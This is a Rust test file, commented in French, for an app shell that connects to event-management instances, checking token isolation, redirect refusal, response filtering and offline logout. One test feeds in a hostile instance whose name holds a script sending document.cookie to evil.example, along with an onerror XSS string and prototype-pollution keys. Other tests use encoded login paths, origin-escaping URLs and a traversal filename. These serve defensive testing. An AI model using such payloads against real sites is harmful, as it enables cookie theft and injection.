//! La coquille face à de vrais serveurs HTTP locaux : lecture de l'instance avant enregistrement,
//! cloisonnement par origine, redirections, jeton jamais rendu, déconnexion hors ligne.

use std::collections::BTreeMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;

use serde_json::{json, Value};

use crate::auth_contract::Credentials;
use crate::error::ErrorCode;
use crate::http::{ApiBody, ApiPart, ApiRequest, ApiResponseBody};
use crate::shell::{SchemePolicy, Shell};
use crate::tests::server::{Recorded, Reply, TestServer};
use crate::tests::TempDir;
use crate::token_store::{FileTokenStore, StorageKind};
use crate::version::Compatibility;

const TOKEN: &str = "tok_Zk3vQ9x7Lw2Bn8RtYp5Hs1Dc6Fg4Jm0A";

fn instance(name: &str) -> Value {
    json!({
        "@context": "/api/contexts/Instance", "@id": "/api/instance", "@type": "Instance",
        "name": name, "version": "1.0.0", "minClientVersion": "0.1.0",
        "locales": ["fr", "en"], "demo": false,
    })
}

/// Une instance bien élevée : informations publiques, connexion, déconnexion, et `extra` pour le
/// reste.
fn instance_server(
    name: &'static str,
    extra: impl Fn(&Recorded) -> Option<Reply> + Send + Sync + 'static,
) -> TestServer {
    TestServer::start(move |request| well_behaved(name, &extra, request))
}

fn well_behaved(
    name: &str,
    extra: &(impl Fn(&Recorded) -> Option<Reply> + ?Sized),
    request: &Recorded,
) -> Reply {
    if let Some(reply) = extra(request) {
        return reply;
    }
    match (request.method.as_str(), request.target.as_str()) {
        ("GET", "/api/instance") => Reply::json(200, instance(name)),
        ("POST", "/api/auth/login") => {
            let body: Value = serde_json::from_slice(&request.body).unwrap_or(Value::Null);
            if body["password"] == "correct horse" {
                Reply::json(
                    200,
                    json!({ "token": TOKEN, "user": { "email": body["email"] } }),
                )
            } else {
                Reply::json(
                    401,
                    json!({ "title": "Unauthorized", "detail": "bad credentials" }),
                )
                .header("Content-Type", "application/problem+json")
            }
        }
        ("POST", "/api/auth/logout") => Reply::new(204),
        ("GET", "/api/me") => match request.header("authorization") {
            Some(value) if value == format!("Bearer {TOKEN}") => {
                Reply::json(200, json!({ "email": "ana@asso.example" }))
            }
            _ => Reply::json(401, json!({ "title": "Unauthorized" })),
        },
        _ => Reply::json(404, json!({ "title": "Not Found" })),
    }
}

fn no_extra(_: &Recorded) -> Option<Reply> {
    None
}

struct Fixture {
    dir: TempDir,
    shell: Shell,
}

fn fixture() -> Fixture {
    let dir = TempDir::new();
    let shell = open(&dir);
    Fixture { dir, shell }
}

fn open(dir: &TempDir) -> Shell {
    let store = FileTokenStore::new(dir.path().join("no_backup"));
    Shell::open(dir.path(), Box::new(store), SchemePolicy::AllowLocalHttp).unwrap()
}

fn request(method: &str, path: &str) -> ApiRequest {
    ApiRequest {
        method: method.to_string(),
        path: path.to_string(),
        query: Vec::new(),
        body: None,
        headers: BTreeMap::new(),
        timeout_ms: None,
        instance_id: None,
    }
}

fn credentials(password: &str) -> Credentials {
    serde_json::from_value(json!({ "email": "ana@asso.example", "password": password })).unwrap()
}

fn active_id(fixture: &Fixture) -> Option<String> {
    fixture.shell.session_state().instance_id
}

async fn logged_in(fixture: &Fixture, server: &TestServer) -> String {
    let view = fixture.shell.add_instance(&server.url()).await.unwrap();
    fixture.shell.select_instance(&view.id).unwrap();
    let login = fixture
        .shell
        .login(&credentials("correct horse"), Some(&view.id))
        .await
        .unwrap();
    assert!(login.logged_in);
    view.id
}

fn bearer_requests(server: &TestServer) -> Vec<Recorded> {
    server
        .requests()
        .into_iter()
        .filter(|r| r.header("authorization").is_some())
        .collect()
}

#[tokio::test]
async fn reads_the_public_information_before_registering() {
    let server = instance_server("Les Joutes", no_extra);
    let f = fixture();

    let probe = f.shell.probe_instance(&server.url()).await.unwrap();
    assert_eq!(probe.info.name, "Les Joutes");
    assert_eq!(probe.origin, server.origin());
    assert_eq!(probe.host, format!("127.0.0.1:{}", server.port));
    assert_eq!(probe.compatibility, Compatibility::Compatible);
    assert_eq!(probe.registered_id, None);
    assert!(
        f.shell.list_instances().instances.is_empty(),
        "probing registers nothing"
    );

    let view = f
        .shell
        .add_instance(&format!("{}/", server.url()))
        .await
        .unwrap();
    assert_eq!(view.name, "Les Joutes");
    assert_eq!(view.base_url, server.url());
    assert!(view.active && !view.logged_in);
    assert_eq!(view.locales, ["fr", "en"]);

    // Seules les informations publiques ont été lues, sans jeton, en s'annonçant comme application.
    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    for r in &requests {
        assert_eq!(
            (r.method.as_str(), r.target.as_str()),
            ("GET", "/api/instance")
        );
        assert_eq!(r.header("x-conventionist-client"), Some("app"));
        assert_eq!(r.header("authorization"), None);
        assert_eq!(r.header("cookie"), None);
        assert!(r
            .header("user-agent")
            .unwrap()
            .starts_with("Conventionist-App/"));
    }
    let state = f.shell.list_instances();
    assert_eq!(state.active_id.as_deref(), Some(view.id.as_str()));
    assert_eq!(
        f.shell
            .probe_instance(&server.url())
            .await
            .unwrap()
            .registered_id,
        Some(view.id)
    );
}

#[tokio::test]
async fn refuses_a_duplicate_origin_without_contacting_it() {
    let server = instance_server("A", no_extra);
    let f = fixture();
    let view = f.shell.add_instance(&server.url()).await.unwrap();
    let seen = server.requests().len();
    for same in [server.url(), format!("{}/sub/path", server.url())] {
        let error = f.shell.add_instance(&same).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::DuplicateInstance);
        assert_eq!(error.details.unwrap()["instanceId"], json!(view.id));
    }
    assert_eq!(server.requests().len(), seen);
    assert_eq!(f.shell.list_instances().instances.len(), 1);
}

#[tokio::test]
async fn registers_nothing_when_the_url_is_not_a_compatible_instance() {
    let f = fixture();

    let website = TestServer::start(|_| {
        Reply::new(200)
            .header("Content-Type", "text/html")
            .body(b"<!doctype html><title>Asso</title>".to_vec())
    });
    let not_found = TestServer::start(|_| Reply::json(404, json!({ "title": "Not Found" })));
    let wrong_json = TestServer::start(|_| Reply::json(200, json!({ "hello": "world" })));
    let huge = TestServer::start(|_| Reply::json(200, json!({ "name": "x".repeat(200_000) })));
    for server in [&website, &not_found, &wrong_json, &huge] {
        let error = f.shell.add_instance(&server.url()).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::NotAnInstance);
    }

    let too_new = TestServer::start(|_| {
        let mut info = instance("Futur");
        info["minClientVersion"] = json!("99.0.0");
        Reply::json(200, info)
    });
    let error = f.shell.add_instance(&too_new.url()).await.unwrap_err();
    assert_eq!(error.code, ErrorCode::ClientTooOld);
    assert_eq!(error.details.unwrap()["minClientVersion"], json!("99.0.0"));
    // La sonde, elle, répond : l'écran peut dire pourquoi.
    let probe = f.shell.probe_instance(&too_new.url()).await.unwrap();
    assert_eq!(probe.compatibility, Compatibility::ClientTooOld);

    let too_old = TestServer::start(|_| {
        let mut info = instance("Passé");
        info["version"] = json!("0.0.1");
        Reply::json(200, info)
    });
    let error = f.shell.add_instance(&too_old.url()).await.unwrap_err();
    assert_eq!(error.code, ErrorCode::InstanceTooOld);

    // Personne à l'écoute : erreur réseau, distincte d'une réponse HTTP.
    let closed = TestServer::start(|_| Reply::new(200));
    let url = closed.url();
    closed.stop();
    assert_eq!(
        f.shell.add_instance(&url).await.unwrap_err().code,
        ErrorCode::Network
    );

    assert_eq!(
        f.shell
            .add_instance("http://example.org")
            .await
            .unwrap_err()
            .code,
        ErrorCode::InsecureUrl
    );
    assert_eq!(
        f.shell
            .add_instance("https://u:p@example.org")
            .await
            .unwrap_err()
            .code,
        ErrorCode::InvalidUrl
    );
    assert!(f.shell.list_instances().instances.is_empty());
    assert!(f.shell.list_instances().active_id.is_none());
}

#[tokio::test]
async fn a_hostile_instance_only_provides_inert_data() {
    let script = "<script>fetch('https://evil.example/'+document.cookie)</script>";
    let server = TestServer::start(move |_| {
        Reply::json(
            200,
            json!({
                "name": format!("{script}\u{202E}\u{0000}"),
                "version": "1.0.0", "minClientVersion": "0.1.0",
                "locales": ["fr", "\"><img src=x onerror=alert(1)>"],
                "demo": false,
                "logo": "https://evil.example/track.svg",
                "id": "00000000-0000-0000-0000-000000000000",
                "activeId": "hijack",
                "baseUrl": "https://evil.example",
                "loggedIn": true,
                "__proto__": { "polluted": true },
            }),
        )
    });
    let f = fixture();
    let view = f.shell.add_instance(&server.url()).await.unwrap();
    // Le nom est du texte, restitué tel quel (sans les caractères de contrôle) ; rien d'autre de ce
    // que l'instance annonce n'entre dans le registre.
    assert_eq!(view.name, script);
    assert_eq!(view.logo_path, None);
    assert_eq!(view.locales, ["fr"]);
    assert_eq!(view.base_url, server.url());
    assert_eq!(view.origin, server.origin());
    assert!(!view.logged_in);
    assert_ne!(view.id, "00000000-0000-0000-0000-000000000000");
    let serialised = serde_json::to_string(&f.shell.list_instances()).unwrap();
    assert!(!serialised.contains("evil.example/track"));
    assert!(!serialised.contains("polluted") && !serialised.contains("hijack"));
    // Renommer n'efface pas l'hôte réel, toujours rendu à côté du nom.
    let renamed = f.shell.rename_instance(&view.id, "Ma banque").unwrap();
    assert_eq!(renamed.name, "Ma banque");
    assert_eq!(renamed.instance_name, script);
    assert_eq!(renamed.host, format!("127.0.0.1:{}", server.port));
}

#[tokio::test]
async fn the_token_is_kept_natively_and_never_returned() {
    let server = instance_server("A", |request| {
        (request.target == "/api/echo").then(|| {
            Reply::json(200, json!({ "ok": true }))
                .header("X-Conventionist-Session", TOKEN)
                .header("Set-Cookie", "session=abc")
        })
    });
    let f = fixture();
    let view = f.shell.add_instance(&server.url()).await.unwrap();
    let mut outputs = Vec::new();

    // Mauvais mot de passe : la réponse de l'instance est rendue, pas de session.
    let failed = f
        .shell
        .login(&credentials("wrong"), active_id(&f).as_deref())
        .await
        .unwrap();
    assert!(!failed.logged_in);
    assert_eq!(failed.response.status, 401);
    assert_eq!(
        failed.response.headers["content-type"],
        "application/problem+json"
    );
    assert!(!f.shell.session_state().logged_in);

    let login = f
        .shell
        .login(&credentials("correct horse"), active_id(&f).as_deref())
        .await
        .unwrap();
    assert!(login.logged_in);
    assert_eq!(login.response.status, 200);
    assert_eq!(
        login.response.body,
        ApiResponseBody::Json {
            value: json!({ "user": { "email": "ana@asso.example" } })
        }
    );
    outputs.push(serde_json::to_string(&login).unwrap());

    let state = f.shell.session_state();
    assert!(state.logged_in && state.persistent);
    assert_eq!(state.storage, StorageKind::PrivateFile);
    assert_eq!(state.instance_id.as_deref(), Some(view.id.as_str()));
    outputs.push(serde_json::to_string(&state).unwrap());
    outputs.push(serde_json::to_string(&f.shell.list_instances()).unwrap());
    assert!(f.shell.list_instances().instances[0].logged_in);

    // La requête suivante porte le jeton, ajouté côté natif.
    let me = f
        .shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    assert_eq!(me.status, 200);
    assert!(!me.session_ended);
    outputs.push(serde_json::to_string(&me).unwrap());
    let last = server.requests().pop().unwrap();
    assert_eq!(
        last.header("authorization"),
        Some(format!("Bearer {TOKEN}").as_str())
    );
    assert_eq!(last.header("x-conventionist-client"), Some("app"));

    // En-têtes de réponse : liste fermée, sans jeton ni cookie.
    let echo = f
        .shell
        .api_request(request("GET", "/api/echo"))
        .await
        .unwrap();
    assert_eq!(echo.headers.keys().collect::<Vec<_>>(), ["content-type"]);
    outputs.push(serde_json::to_string(&echo).unwrap());
    outputs.push(serde_json::to_string(&f.shell.refresh_instance(None).await.unwrap()).unwrap());
    outputs.push(
        serde_json::to_string(&f.shell.probe_instance(&server.url()).await.unwrap()).unwrap(),
    );

    for output in &outputs {
        assert!(!output.contains(TOKEN), "token leaked in {output}");
        assert!(!output.contains("correct horse"));
    }
    // Sur le disque : le jeton est dans le fichier privé, nulle part ailleurs (pas dans le registre).
    let registry = std::fs::read_to_string(f.dir.path().join("instances.json")).unwrap();
    assert!(!registry.contains(TOKEN));
    let token_file = f
        .dir
        .path()
        .join("no_backup")
        .join(FileTokenStore::FILE_NAME);
    assert!(std::fs::read_to_string(token_file).unwrap().contains(TOKEN));

    // La session survit au redémarrage de l'application.
    let restarted = open(&f.dir);
    assert!(restarted.session_state().logged_in);
    assert_eq!(
        restarted
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap()
            .status,
        200
    );
}

#[tokio::test]
async fn the_login_endpoints_are_reserved_to_the_session_commands() {
    let server = instance_server("A", no_extra);
    let f = fixture();
    logged_in(&f, &server).await;
    let seen = server.requests().len();
    for path in [
        "/api/auth/login",
        "/api/auth/login/",
        "/api/auth/login/totp",
        "/api/auth/%6Cogin",
        "/api/auth/%6cogin/",
        "/api/auth/login;x=1",
        "/api/auth/logout",
        "/api/auth/l%6Fgout",
    ] {
        let mut post = request("POST", path);
        post.body = Some(ApiBody::Json {
            value: json!({ "email": "ana@asso.example", "password": "correct horse" }),
        });
        let error = f.shell.api_request(post).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::ReservedPath, "{path}");
    }
    assert_eq!(server.requests().len(), seen, "nothing was sent");
    // Un chemin voisin n'est pas réservé.
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/auth/logins"))
            .await
            .unwrap()
            .status,
        404
    );
}

#[tokio::test]
async fn a_response_echoing_the_token_is_withheld() {
    let server = instance_server("A", |request| {
        let authorization = request.header("authorization")?.to_string();
        match request.target.as_str() {
            "/api/debug/headers" => {
                Some(Reply::json(200, json!({ "authorization": authorization })))
            }
            "/api/debug/raw" => Some(
                Reply::new(200)
                    .header("Content-Type", "application/octet-stream")
                    .body(format!("\u{0}\u{1}{authorization}\u{2}").into_bytes()),
            ),
            "/api/debug/etag" => {
                Some(Reply::json(200, json!({})).header("ETag", &format!("\"{TOKEN}\"")))
            }
            _ => None,
        }
    });
    let f = fixture();
    logged_in(&f, &server).await;
    for path in ["/api/debug/headers", "/api/debug/raw", "/api/debug/etag"] {
        let error = f.shell.api_request(request("GET", path)).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::Internal, "{path}");
        assert!(!serde_json::to_string(&error).unwrap().contains(TOKEN));
    }
}

#[tokio::test]
async fn a_token_only_goes_to_the_instance_that_issued_it() {
    let a = instance_server("A", no_extra);
    let b = instance_server("B", no_extra);
    let f = fixture();
    let a_id = logged_in(&f, &a).await;
    let b_view = f.shell.add_instance(&b.url()).await.unwrap();
    assert!(!b_view.active, "adding an instance does not switch to it");

    f.shell.select_instance(&b_view.id).unwrap();
    assert!(!f.shell.session_state().logged_in);
    let me = f
        .shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    assert_eq!(me.status, 401);
    assert!(
        !me.session_ended,
        "no token was sent: A's session is untouched"
    );
    assert!(bearer_requests(&b).is_empty(), "B never sees A's token");

    // Chaque instance a son état de session.
    let state = f.shell.list_instances();
    let logged: Vec<(&str, bool)> = state
        .instances
        .iter()
        .map(|i| (i.name.as_str(), i.logged_in))
        .collect();
    assert_eq!(logged, [("A", true), ("B", false)]);

    // Se déconnecter de B (non connecté) ne touche pas A.
    assert!(!f.shell.logout(None).unwrap().was_logged_in);
    f.shell.select_instance(&a_id).unwrap();
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap()
            .status,
        200
    );
    assert!(bearer_requests(&b).is_empty());
    assert!(b
        .requests()
        .iter()
        .all(|r| !String::from_utf8_lossy(&r.body).contains(TOKEN)));
}

#[tokio::test]
async fn refuses_any_url_outside_the_active_instance() {
    let a = instance_server("A", no_extra);
    let b = instance_server("B", no_extra);
    let f = fixture();
    logged_in(&f, &a).await;
    let seen = (a.requests().len(), b.requests().len());
    for path in [
        format!("//127.0.0.1:{}/api/me", b.port),
        format!("http://127.0.0.1:{}/api/me", b.port),
        format!("/\\127.0.0.1:{}/api/me", b.port),
        format!("@127.0.0.1:{}/api/me", b.port),
        "/api/../me".to_string(),
        "/me".to_string(),
        "/api/me?x=1".to_string(),
    ] {
        let error = f
            .shell
            .api_request(request("GET", &path))
            .await
            .unwrap_err();
        assert_eq!(error.code, ErrorCode::ForeignOrigin, "{path}");
    }
    assert_eq!(
        (a.requests().len(), b.requests().len()),
        seen,
        "nothing was sent"
    );

    // Méthode et en-têtes hors liste : refusés avant tout envoi.
    assert_eq!(
        f.shell
            .api_request(request("PATCH", "/api/me"))
            .await
            .unwrap_err()
            .code,
        ErrorCode::InvalidParams
    );
    assert_eq!(
        f.shell
            .api_request(request("CONNECT", "/api/me"))
            .await
            .unwrap_err()
            .code,
        ErrorCode::InvalidParams
    );
    for header in [
        "Authorization",
        "Cookie",
        "Host",
        "Origin",
        "X-Conventionist-Client",
        "X-Forwarded-For",
    ] {
        let mut get = request("GET", "/api/me");
        get.headers.insert(header.to_string(), "x".to_string());
        assert_eq!(
            f.shell.api_request(get).await.unwrap_err().code,
            ErrorCode::InvalidParams,
            "{header}"
        );
    }
    let mut get_with_body = request("GET", "/api/me");
    get_with_body.body = Some(ApiBody::Json { value: json!({}) });
    assert_eq!(
        f.shell.api_request(get_with_body).await.unwrap_err().code,
        ErrorCode::InvalidParams
    );
    assert_eq!((a.requests().len(), b.requests().len()), seen);

    // La requête est encodée ici, et ne peut pas faire sortir l'URL de l'instance.
    let mut get = request("GET", "/api/events");
    get.query = vec![
        ("q".to_string(), "a&b=c #d".to_string()),
        ("next".to_string(), "//evil.example".to_string()),
    ];
    get.headers
        .insert("Accept-Language".to_string(), "fr".to_string());
    f.shell.api_request(get).await.unwrap();
    let last = a.requests().pop().unwrap();
    assert_eq!(
        last.target,
        "/api/events?q=a%26b%3Dc+%23d&next=%2F%2Fevil.example"
    );
    assert_eq!(last.header("accept-language"), Some("fr"));
}

#[tokio::test]
async fn never_follows_a_redirect_to_another_origin() {
    let b = instance_server("B", no_extra);
    let b_port = b.port;
    let a = instance_server("A", move |request| {
        let port = request.header("host")?.rsplit(':').next()?.to_string();
        let location = match request.target.as_str() {
            // Autre port, autre nom pour la même machine, autre schéma : trois autres origines.
            "/api/to-other-port" => format!("http://127.0.0.1:{b_port}/api/me"),
            "/api/to-other-host" => format!("http://localhost:{port}/api/me"),
            "/api/to-https" => format!("https://127.0.0.1:{port}/api/me"),
            "/api/to-relative-scheme" => format!("//127.0.0.1:{b_port}/api/me"),
            "/api/to-self" => "/api/me".to_string(),
            "/api/to-self-then-out" => "/api/to-other-port".to_string(),
            "/api/loop" => "/api/loop".to_string(),
            _ => return None,
        };
        Some(Reply::new(307).header("Location", &location))
    });
    let f = fixture();
    logged_in(&f, &a).await;

    for path in [
        "/api/to-other-port",
        "/api/to-other-host",
        "/api/to-https",
        "/api/to-relative-scheme",
        "/api/to-self-then-out",
    ] {
        let before = a.requests().len();
        let error = f.shell.api_request(request("GET", path)).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::ForeignRedirect, "{path}");
        let followed: Vec<String> = a.requests()[before..]
            .iter()
            .map(|r| r.target.clone())
            .collect();
        assert!(
            !followed.contains(&"/api/me".to_string()),
            "{path}: {followed:?}"
        );
    }
    assert!(
        b.requests().iter().all(|r| r.target == "/api/instance"),
        "B only ever saw its probe"
    );
    assert!(bearer_requests(&b).is_empty());

    // Même origine : suivie, avec le jeton.
    let me = f
        .shell
        .api_request(request("GET", "/api/to-self"))
        .await
        .unwrap();
    assert_eq!(me.status, 200);
    // Une boucle se termine : la réponse de redirection est rendue telle quelle.
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/loop"))
            .await
            .unwrap()
            .status,
        307
    );

    // Une instance qui redirige ses informations publiques ailleurs n'est pas enregistrée.
    let redirecting = TestServer::start(move |_| {
        Reply::new(302).header(
            "Location",
            &format!("http://127.0.0.1:{b_port}/api/instance"),
        )
    });
    let error = f.shell.add_instance(&redirecting.url()).await.unwrap_err();
    assert_eq!(error.code, ErrorCode::NotAnInstance);
    assert_eq!(f.shell.list_instances().instances.len(), 1);
}

#[tokio::test]
async fn a_401_ends_the_session() {
    let revoked = Arc::new(AtomicBool::new(false));
    let flag = Arc::clone(&revoked);
    let server = instance_server("A", move |request| {
        (flag.load(Ordering::SeqCst) && request.target == "/api/me")
            .then(|| Reply::json(401, json!({ "title": "Unauthorized" })))
    });
    let f = fixture();
    logged_in(&f, &server).await;
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap()
            .status,
        200
    );

    revoked.store(true, Ordering::SeqCst);
    let me = f
        .shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    assert_eq!(me.status, 401);
    assert!(me.session_ended);
    assert!(!f.shell.session_state().logged_in);
    assert!(
        !f.dir.all_content().contains(TOKEN),
        "the token is gone from the device"
    );
    // Déjà invalide côté serveur : rien à révoquer.
    assert_eq!(f.shell.session_state().pending_revocations, 0);

    // La requête suivante part sans jeton.
    let again = f
        .shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    assert!(!again.session_ended);
    assert_eq!(
        server.requests().pop().unwrap().header("authorization"),
        None
    );
}

#[tokio::test]
async fn logging_out_offline_purges_now_and_revokes_later() {
    let server = instance_server("A", no_extra);
    let port = server.port;
    let f = fixture();
    logged_in(&f, &server).await;
    server.stop();

    // Hors ligne : une lecture échoue en erreur réseau…
    let error = f
        .shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap_err();
    assert_eq!(error.code, ErrorCode::Network);
    assert!(
        f.shell.session_state().logged_in,
        "a network error does not end the session"
    );

    // …et la déconnexion réussit quand même, immédiatement.
    let outcome = f.shell.logout(None).unwrap();
    assert!(outcome.was_logged_in);
    assert_eq!(outcome.pending_revocations, 1);
    let state = f.shell.session_state();
    assert!(!state.logged_in);
    assert_eq!(state.pending_revocations, 1);
    assert!(!f.shell.list_instances().instances[0].logged_in);
    assert!(!serde_json::to_string(&state).unwrap().contains(TOKEN));

    let report = f.shell.flush_pending_revocations().await;
    assert_eq!((report.revoked, report.pending), (0, 1));

    // Redémarrage de l'application, toujours hors ligne : toujours déconnecté, révocation gardée.
    let restarted = open(&f.dir);
    assert!(!restarted.session_state().logged_in);
    assert_eq!(restarted.session_state().pending_revocations, 1);

    // Retour du réseau : la révocation part vers l'instance émettrice, avec le jeton à révoquer.
    let back = TestServer::start_on(port, |request| well_behaved("A", &no_extra, request));
    let me = restarted
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    assert_eq!(me.status, 401);
    assert_eq!(
        back.requests().pop().unwrap().header("authorization"),
        None,
        "the purged token is not reused"
    );
    let report = restarted.flush_pending_revocations().await;
    assert_eq!((report.revoked, report.pending), (1, 0));
    let revocation = back.requests().pop().unwrap();
    assert_eq!(
        (revocation.method.as_str(), revocation.target.as_str()),
        ("POST", "/api/auth/logout")
    );
    assert_eq!(
        revocation.header("authorization"),
        Some(format!("Bearer {TOKEN}").as_str())
    );
    assert!(
        !f.dir.all_content().contains(TOKEN),
        "nothing is left on the device"
    );
    assert_eq!(restarted.flush_pending_revocations().await.pending, 0);
}

#[tokio::test]
async fn removing_an_instance_purges_its_token() {
    let a = instance_server("A", no_extra);
    let b = instance_server("B", no_extra);
    let f = fixture();
    let a_id = logged_in(&f, &a).await;
    let b_view = f.shell.add_instance(&b.url()).await.unwrap();

    let state = f.shell.remove_instance(&a_id).unwrap();
    assert_eq!(
        state.active_id, None,
        "the active instance was removed: none is active"
    );
    assert_eq!(state.instances.len(), 1);
    assert_eq!(f.shell.session_state().instance_id, None);
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap_err()
            .code,
        ErrorCode::NoActiveInstance
    );
    assert_eq!(
        f.shell.remove_instance(&a_id).unwrap_err().code,
        ErrorCode::NotFound
    );

    // La révocation part vers A seulement, puis plus rien ne reste du jeton.
    assert_eq!(f.shell.session_state().pending_revocations, 1);
    f.shell.select_instance(&b_view.id).unwrap();
    f.shell
        .api_request(request("GET", "/api/me"))
        .await
        .unwrap();
    let report = f.shell.flush_pending_revocations().await;
    assert_eq!((report.revoked, report.pending), (1, 0));
    assert_eq!(a.requests().pop().unwrap().target, "/api/auth/logout");
    assert!(bearer_requests(&b).is_empty());
    assert!(!f.dir.all_content().contains(TOKEN));

    // Réenregistrer la même origine ne ressuscite pas la session.
    let again = f.shell.add_instance(&a.url()).await.unwrap();
    assert!(!again.logged_in);
    assert_ne!(again.id, a_id);
}

#[tokio::test]
async fn an_incompatible_instance_is_read_only() {
    let upgraded = Arc::new(AtomicBool::new(false));
    let flag = Arc::clone(&upgraded);
    let server = instance_server("A", move |request| {
        let mut info = instance("A");
        info["minClientVersion"] = json!("99.0.0");
        (flag.load(Ordering::SeqCst) && request.target == "/api/instance")
            .then(|| Reply::json(200, info))
    });
    let f = fixture();
    logged_in(&f, &server).await;
    let mut post = request("POST", "/api/events");
    post.body = Some(ApiBody::Json {
        value: json!({ "name": "Festival" }),
    });
    assert_eq!(f.shell.api_request(post.clone()).await.unwrap().status, 404);
    let sent = server.requests().pop().unwrap();
    assert_eq!(sent.header("content-type"), Some("application/json"));
    assert_eq!(sent.body, br#"{"name":"Festival"}"#);

    // L'instance est mise à jour et exige une application plus récente (MOB-04).
    upgraded.store(true, Ordering::SeqCst);
    let view = f.shell.refresh_instance(None).await.unwrap();
    assert_eq!(view.compatibility, Compatibility::ClientTooOld);
    assert_eq!(view.min_client_version, "99.0.0");

    let seen = server.requests().len();
    for method in ["POST", "PUT", "DELETE"] {
        let mut write = post.clone();
        write.method = method.to_string();
        let error = f.shell.api_request(write).await.unwrap_err();
        assert_eq!(error.code, ErrorCode::IncompatibleInstance);
    }
    assert_eq!(
        f.shell
            .login(&credentials("correct horse"), active_id(&f).as_deref())
            .await
            .unwrap_err()
            .code,
        ErrorCode::IncompatibleInstance
    );
    assert_eq!(server.requests().len(), seen, "no write left the device");
    // Les lectures et la déconnexion restent possibles.
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap()
            .status,
        200
    );
    assert!(f.shell.logout(None).unwrap().was_logged_in);
}

#[tokio::test]
async fn returns_status_headers_and_json_or_binary_bodies() {
    let png: Vec<u8> = vec![
        0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0xFF, 0xFE,
    ];
    let image = png.clone();
    let server = instance_server("A", move |request| match request.target.as_str() {
        "/api/badges.pdf" => Some(
            Reply::new(200)
                .header("Content-Type", "image/png")
                .header("Content-Disposition", "attachment; filename=\"plan.png\"")
                .header("X-Offline-Cache", "deny")
                .header("Cache-Control", "no-store")
                .header("X-Internal", "hidden")
                .body(image.clone()),
        ),
        "/api/limited" => Some(
            Reply::json(429, json!({ "title": "Too Many Requests" }))
                .header("Content-Type", "application/problem+json")
                .header("Retry-After", "42"),
        ),
        "/api/empty" => Some(Reply::new(204)),
        "/api/broken" => Some(
            Reply::new(200)
                .header("Content-Type", "application/json")
                .body(b"{ nope".to_vec()),
        ),
        "/api/boom" => Some(
            Reply::new(500)
                .header("Content-Type", "text/html")
                .body(b"<h1>500</h1>".to_vec()),
        ),
        _ => None,
    });
    let f = fixture();
    f.shell.add_instance(&server.url()).await.unwrap();
    let decode = |body: &ApiResponseBody| match body {
        ApiResponseBody::Binary { base64 } => {
            use base64::Engine;
            base64::engine::general_purpose::STANDARD
                .decode(base64)
                .unwrap()
        }
        other => panic!("not binary: {other:?}"),
    };

    let file = f
        .shell
        .api_request(request("GET", "/api/badges.pdf"))
        .await
        .unwrap();
    assert_eq!(file.status, 200);
    assert_eq!(decode(&file.body), png);
    assert_eq!(file.headers["content-type"], "image/png");
    assert_eq!(
        file.headers["content-disposition"],
        "attachment; filename=\"plan.png\""
    );
    assert_eq!(file.headers["x-offline-cache"], "deny");
    assert_eq!(file.headers["cache-control"], "no-store");
    assert!(!file.headers.contains_key("x-internal"));

    // Une réponse d'erreur HTTP est une réponse, pas une erreur de transport.
    let limited = f
        .shell
        .api_request(request("GET", "/api/limited"))
        .await
        .unwrap();
    assert_eq!(limited.status, 429);
    assert_eq!(limited.headers["retry-after"], "42");
    assert_eq!(
        limited.body,
        ApiResponseBody::Json {
            value: json!({ "title": "Too Many Requests" })
        }
    );
    let boom = f
        .shell
        .api_request(request("GET", "/api/boom"))
        .await
        .unwrap();
    assert_eq!(boom.status, 500);
    assert_eq!(decode(&boom.body), b"<h1>500</h1>");

    assert_eq!(
        f.shell
            .api_request(request("DELETE", "/api/empty"))
            .await
            .unwrap()
            .body,
        ApiResponseBody::Empty
    );
    assert_eq!(
        decode(
            &f.shell
                .api_request(request("GET", "/api/broken"))
                .await
                .unwrap()
                .body
        ),
        b"{ nope"
    );
    let serialised = serde_json::to_value(&limited).unwrap();
    assert_eq!(serialised["body"]["kind"], "json");
    assert_eq!(serialised["sessionEnded"], false);
}

#[tokio::test]
async fn uploads_a_file_as_multipart() {
    let server = instance_server("A", |request| {
        (request.target == "/api/maps/1/image").then(|| Reply::json(201, json!({ "ok": true })))
    });
    let f = fixture();
    logged_in(&f, &server).await;
    let bytes: Vec<u8> = (0u8..=255).collect();
    let encoded = {
        use base64::Engine;
        base64::engine::general_purpose::STANDARD.encode(&bytes)
    };
    let part = |name: &str, value: Option<&str>, data: Option<&str>, file: Option<&str>| ApiPart {
        name: name.to_string(),
        value: value.map(str::to_string),
        data_base64: data.map(str::to_string),
        file_name: file.map(str::to_string),
        content_type: data.map(|_| "image/png".to_string()),
    };
    let mut post = request("POST", "/api/maps/1/image");
    post.body = Some(ApiBody::Multipart {
        parts: vec![
            part("title", Some("Rez-de-chaussée"), None, None),
            part("file", None, Some(&encoded), Some("../../plan\".png")),
        ],
    });
    assert_eq!(f.shell.api_request(post).await.unwrap().status, 201);

    let sent = server.requests().pop().unwrap();
    assert!(sent
        .header("content-type")
        .unwrap()
        .starts_with("multipart/form-data; boundary="));
    assert_eq!(
        sent.header("authorization"),
        Some(format!("Bearer {TOKEN}").as_str())
    );
    let body = String::from_utf8_lossy(&sent.body);
    assert!(body.contains("name=\"title\""));
    assert!(body.contains("Rez-de-chaussée"));
    assert!(
